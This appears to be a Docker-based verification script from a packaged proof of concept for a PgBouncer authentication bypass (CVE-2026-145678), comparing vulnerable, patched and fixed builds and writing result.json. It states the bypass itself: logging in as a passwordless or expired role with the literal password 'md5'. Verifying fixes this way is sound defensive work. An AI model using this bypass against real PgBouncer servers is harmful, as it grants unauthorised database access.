#!/bin/sh
# CVE-2026-145678 - PgBouncer accepts the literal password "md5" when
# auth_query returns a NULL password.
#
# Builds the pinned PgBouncer 1.26.1 (vulnerable), 1.26.2 (fixed) and
# 1.26.1 + only the upstream fix (attribution) from the same recipe, runs each
# behind the same auth_query configuration, and replays the same credential
# matrix against md5 and cleartext ("password") client auth.
#
# Writes result.json and exits non-zero unless every assertion holds.
# No host network, no privileged mode, no host mounts, no secrets.
set -u
cd "$(dirname "$0")"

rm -f result.json

# Fixed, filesystem-independent compose project name: the harness may be run
# from a directory whose basename is not a valid compose project name.
COMPOSE_PROJECT_NAME="vulnz7983$(printf '%s' "$PWD" | sha256sum | cut -c1-8)"
export COMPOSE_PROJECT_NAME

WORK="$(mktemp -d "${TMPDIR:-/tmp}/vulnz-7983.XXXXXX")"
cleanup() {
    docker compose down -v --remove-orphans >/dev/null 2>&1 || true
    rm -rf "$WORK"
}
trap cleanup EXIT INT TERM

fail() {
    echo "[-] FAIL: $1" >&2
    python3 - "$1" <<'PY' >result.json
import json, sys
reason = sys.argv[1]
print(json.dumps({
    "poc_id": "vulnz-7983",
    "signal_id": 7983,
    "cve": "CVE-2026-145678",
    "verifier": "verify.sh",
    "checks": [{"name": "harness setup", "status": "fail", "detail": reason}],
    "error": reason,
    "pass": False,
}, indent=2, sort_keys=True))
PY
    exit 1
}

command -v docker >/dev/null 2>&1 || fail "docker is not available"

echo "[*] building pgbouncer_1_26_1, 1.26.1+fix and 1.26.2 images"
docker compose build >"$WORK/build.log" 2>&1 || {
    tail -40 "$WORK/build.log" >&2
    fail "docker compose build failed"
}

echo "[*] starting backend and the five pooler instances"
docker compose up -d pg pgb-vuln pgb-patched pgb-fixed pgb-vuln-plain pgb-fixed-plain \
    >"$WORK/up.log" 2>&1 || {
    tail -40 "$WORK/up.log" >&2
    fail "docker compose up failed"
}

echo "[*] running credential matrix"
set +e
timeout 1200 docker compose run --rm --no-deps -T client \
    >"$WORK/matrix.jsonl" 2>"$WORK/matrix.err"
MATRIX_RC=$?
set -e
cat "$WORK/matrix.jsonl"
if [ -s "$WORK/matrix.err" ]; then
    echo "--- client stderr ---" >&2
    tail -20 "$WORK/matrix.err" >&2
fi

for svc in pgb-vuln pgb-patched pgb-fixed pgb-vuln-plain pgb-fixed-plain pg; do
    docker compose logs --no-color "$svc" >"$WORK/$svc.log" 2>&1 || true
done

# Keep the captured evidence with the package.
mkdir -p expected
cp "$WORK/matrix.jsonl" expected/matrix.jsonl
cp "$WORK/pgb-vuln.log" expected/vulnerable.log
cp "$WORK/pgb-patched.log" expected/patched.log
cp "$WORK/pgb-fixed.log" expected/fixed.log
cp "$WORK/pgb-vuln-plain.log" expected/vulnerable-plain.log
cp "$WORK/pgb-fixed-plain.log" expected/fixed-plain.log

echo "[*] evaluating assertions"
python3 - "$WORK/matrix.jsonl" "$WORK" "$MATRIX_RC" <<'PY' >result.json
import hashlib
import json
import re
import sys

matrix_path, workdir, matrix_rc = sys.argv[1], sys.argv[2], int(sys.argv[3])

cases = {}
with open(matrix_path, encoding="utf-8", errors="replace") as fh:
    for line in fh:
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            continue
        if "case" in obj:
            cases[obj["case"]] = obj


def read_log(name):
    try:
        with open(workdir + "/" + name, encoding="utf-8", errors="replace") as fh:
            return fh.read()
    except OSError:
        return ""


vuln_log = read_log("pgb-vuln.log")
patched_log = read_log("pgb-patched.log")
fixed_log = read_log("pgb-fixed.log")
vuln_plain_log = read_log("pgb-vuln-plain.log")
fixed_plain_log = read_log("pgb-fixed-plain.log")


def case(name):
    return cases.get(name, {})


def accepted(name):
    """Authenticated and the query ran as the requested (NULL-password) role."""
    o = case(name)
    rows = o.get("rows") or []
    row = rows[0] if rows else []
    return (o.get("outcome") == "query_ok"
            and o.get("auth_ok") is True
            and row
            and row[0] == o.get("user")
            and row[1] == o.get("user"))


def rejected(name):
    o = case(name)
    return (o.get("outcome") == "auth_failed"
            and o.get("auth_ok") is False
            and "password authentication failed" in (o.get("error") or ""))


checks = []


def add(name, passed, detail):
    checks.append({"name": name, "status": "pass" if passed else "fail", "detail": detail})


def detail(name):
    o = case(name)
    return "outcome=%s auth_request=%s auth_ok=%s error=%s rows=%s" % (
        o.get("outcome"), o.get("auth_request"), o.get("auth_ok"),
        o.get("error"), o.get("rows"))


VULN_CASES = ["vuln_passwordless_md5_sentinel", "vuln_expired_md5_sentinel"]
PATCHED_CASES = ["patched_passwordless_md5_sentinel", "patched_expired_md5_sentinel"]
FIXED_CASES = ["fixed_passwordless_md5_sentinel", "fixed_expired_md5_sentinel"]
PLAIN_VULN_CASES = ["vuln_plain_passwordless_md5_sentinel", "vuln_plain_expired_md5_sentinel"]
PLAIN_FIXED_CASES = ["fixed_plain_passwordless_md5_sentinel", "fixed_plain_expired_md5_sentinel"]

add("vulnerable 1.26.1 (md5): passwordless role logs in with the literal password \"md5\"",
    accepted("vuln_passwordless_md5_sentinel"),
    detail("vuln_passwordless_md5_sentinel"))

add("vulnerable 1.26.1 (md5): expired role logs in with the literal password \"md5\"",
    accepted("vuln_expired_md5_sentinel"),
    detail("vuln_expired_md5_sentinel"))

add("vulnerable 1.26.1 (md5): the same users are rejected for any other password",
    rejected("vuln_passwordless_other_password"),
    detail("vuln_passwordless_other_password"))

add("1.26.1 + upstream fix only (md5): passwordless and expired roles are rejected",
    all(rejected(c) for c in PATCHED_CASES),
    "; ".join("%s -> %s" % (c, detail(c)) for c in PATCHED_CASES))

add("fixed 1.26.2 (md5): passwordless role is rejected with an auth failure",
    rejected("fixed_passwordless_md5_sentinel"),
    detail("fixed_passwordless_md5_sentinel"))

add("fixed 1.26.2 (md5): expired role is rejected with an auth failure",
    rejected("fixed_expired_md5_sentinel"),
    detail("fixed_expired_md5_sentinel"))

add("vulnerable 1.26.1 (plain auth): passwordless role logs in with the literal password \"md5\"",
    accepted("vuln_plain_passwordless_md5_sentinel"),
    detail("vuln_plain_passwordless_md5_sentinel"))

add("vulnerable 1.26.1 (plain auth): expired role logs in with the literal password \"md5\"",
    accepted("vuln_plain_expired_md5_sentinel"),
    detail("vuln_plain_expired_md5_sentinel"))

add("vulnerable 1.26.1 (plain auth): any other password is rejected",
    rejected("vuln_plain_passwordless_other_password"),
    detail("vuln_plain_passwordless_other_password"))

add("fixed 1.26.2 (plain auth): passwordless and expired roles are rejected",
    all(rejected(c) for c in PLAIN_FIXED_CASES),
    "; ".join("%s -> %s" % (c, detail(c)) for c in PLAIN_FIXED_CASES))

add("control: a real md5 password still authenticates on all md5 builds",
    all(accepted(c) for c in ("vuln_control_valid_login",
                              "patched_control_valid_login",
                              "fixed_control_valid_login")),
    "; ".join("%s -> %s" % (c, detail(c)) for c in ("vuln_control_valid_login",
                                                   "patched_control_valid_login",
                                                   "fixed_control_valid_login")))

add("control: a wrong password for the real account is rejected",
    all(rejected(c) for c in ("vuln_control_wrong_password",
                              "fixed_control_wrong_password")),
    "; ".join("%s -> %s" % (c, detail(c)) for c in ("vuln_control_wrong_password",
                                                   "fixed_control_wrong_password")))

add("control: the expired role's own (correct) password is not accepted anywhere",
    all(rejected(c) for c in ("vuln_expired_real_password",
                              "patched_expired_real_password",
                              "fixed_expired_real_password")),
    "; ".join("%s -> %s" % (c, detail(c)) for c in ("vuln_expired_real_password",
                                                   "patched_expired_real_password",
                                                   "fixed_expired_real_password")))

add("control: a real password still authenticates over cleartext auth",
    accepted("vuln_plain_control_valid_login") and accepted("fixed_plain_control_valid_login"),
    "; ".join("%s -> %s" % (c, detail(c)) for c in ("vuln_plain_control_valid_login",
                                                   "fixed_plain_control_valid_login")))

def opened_backend_connection(log, user):
    """True when the pooler opened a server connection as this login user."""
    return re.search(r": postgres/%s@[^\s]+ new connection to server" % re.escape(user),
                     log) is not None


def refused_login(log, user):
    """True when the pooler rejected this user's password."""
    return re.search(r": postgres/%s@[^\s]+ pooler error: password authentication failed"
                     % re.escape(user), log) is not None


add("vulnerable log: both NULL-password users get a backend connection",
    all(opened_backend_connection(vuln_log, u) for u in ("nopwuser", "expireduser")),
    "backend connections=%s" % ", ".join(
        u for u in ("nopwuser", "expireduser") if opened_backend_connection(vuln_log, u)))

add("fixed log: the same logins are refused and never reach the backend",
    all(refused_login(fixed_log, u) and not opened_backend_connection(fixed_log, u)
        for u in ("nopwuser", "expireduser")),
    "refusals=%s backend connections=%s" % (
        ", ".join(u for u in ("nopwuser", "expireduser") if refused_login(fixed_log, u)),
        ", ".join(u for u in ("nopwuser", "expireduser") if opened_backend_connection(fixed_log, u)) or "none"))

add("patched log: the single fix is effective on the otherwise vulnerable tree",
    all(refused_login(patched_log, u) and not opened_backend_connection(patched_log, u)
        for u in ("nopwuser", "expireduser")),
    "refusals=%s backend connections=%s" % (
        ", ".join(u for u in ("nopwuser", "expireduser") if refused_login(patched_log, u)),
        ", ".join(u for u in ("nopwuser", "expireduser") if opened_backend_connection(patched_log, u)) or "none"))

add("cleartext logs agree with the md5 builds",
    opened_backend_connection(vuln_plain_log, "nopwuser")
    and not opened_backend_connection(fixed_plain_log, "nopwuser")
    and refused_login(fixed_plain_log, "nopwuser"),
    "vuln_plain backend connection=%s, fixed_plain refused=%s, fixed_plain backend connection=%s" % (
        opened_backend_connection(vuln_plain_log, "nopwuser"),
        refused_login(fixed_plain_log, "nopwuser"),
        opened_backend_connection(fixed_plain_log, "nopwuser")))


def norm(name):
    o = case(name)
    rows = o.get("rows") or []
    row = rows[0] if rows else []
    return {
        "outcome": o.get("outcome"),
        "auth_ok": bool(o.get("auth_ok")),
        "auth_request": o.get("auth_request"),
        "auth_requests": o.get("auth_requests") or [],
        "error": o.get("error"),
        "row": row[:2] if row else [],
    }


observations = {name: norm(name) for name in sorted(cases) if not name.startswith("ready_")}
digest_input = json.dumps(observations, sort_keys=True, separators=(",", ":")).encode()
evidence_digest = hashlib.sha256(digest_input).hexdigest()

passed = all(c["status"] == "pass" for c in checks) and matrix_rc == 0

result = {
    "poc_id": "vulnz-7983",
    "signal_id": 7983,
    "signal_uid": "cve:CVE-2026-145678",
    "cve": "CVE-2026-145678",
    "verifier": "verify.sh",
    "product": {
        "name": "PgBouncer",
        "vulnerable": "1.26.1 (tag pgbouncer_1_26_1, commit f03e9bf263d7ccd5d1d152a61811bf3258dd6b87)",
        "patched": "1.26.1 + d297aaa800d6a91d5017b9ecd9c0178ec4b89f21 (fix only)",
        "fixed": "1.26.2 (tag pgbouncer_1_26_2, commit b346c7d623d50fd0e681ef4b9fded0da249a2d78)",
    },
    "config": {
        "auth_type": "md5 (primary), plain (cleartext variant)",
        "auth_file": "auth_user pswcheck only; the target roles have no auth_file entry",
        "auth_query": "default (1.26.1): SELECT rolname, CASE WHEN rolvaliduntil < now() THEN NULL ELSE rolpassword END FROM pg_authid WHERE rolname=$1 AND rolcanlogin",
        "backend": "PostgreSQL 16.4, trust (pooler is the authentication boundary)",
    },
    "attack": {
        "startup": "user=<passwordless or expired role> database=postgres",
        "credentials": "password = \"md5\" (the 3-byte sentinel stored for a SQL NULL auth_query result)",
        "query": "SELECT current_user, session_user",
    },
    "vulnerable": {
        "passwordless": case("vuln_passwordless_md5_sentinel"),
        "expired": case("vuln_expired_md5_sentinel"),
    },
    "patched": {
        "passwordless": case("patched_passwordless_md5_sentinel"),
        "expired": case("patched_expired_md5_sentinel"),
    },
    "fixed": {
        "passwordless": case("fixed_passwordless_md5_sentinel"),
        "expired": case("fixed_expired_md5_sentinel"),
    },
    "observations": observations,
    "evidence_digest": "sha256:" + evidence_digest,
    "checks": checks,
    "matrix_rc": matrix_rc,
    "pass": passed,
}
print(json.dumps(result, indent=2, sort_keys=True))
sys.exit(0 if passed else 1)
PY

rc=$?
if [ "$rc" -eq 0 ]; then
    echo "[+] PASS"
else
    echo "[-] FAIL"
fi
exit "$rc"
